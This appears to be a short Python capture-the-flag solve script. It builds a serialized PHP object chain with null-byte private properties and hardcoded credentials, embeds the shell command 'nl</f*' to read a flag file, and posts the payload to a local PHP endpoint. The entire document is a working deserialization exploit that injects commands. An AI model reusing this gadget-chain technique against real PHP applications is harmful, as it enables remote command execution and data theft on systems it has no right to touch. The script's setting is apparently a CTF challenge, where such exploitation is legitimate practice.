import requests

null = chr(0)
cmd = "nl</f*"

payload = (
    f'O:8:"endpoint":1:{{s:8:"bits2ctf";O:8:"anything":2:{{'
    f's:4:"var1";s:3:"aaa";s:4:"var2";O:3:"CTF":1:{{'
    f's:4:"func";O:4:"bits":3:{{'
    f's:9:"{null}bits{null}cmd";s:{len(cmd)}:"{cmd}";'
    f's:14:"{null}bits{null}username";s:6:"1diot9";'
    f's:14:"{null}bits{null}password";s:8:"BITs2CTF";'
    f'}}}}}}}}'
)

print("Testing payload...")
r = requests.post('http://127.0.0.1:42721/h3r3.php', data={'data': payload})
print(r.text)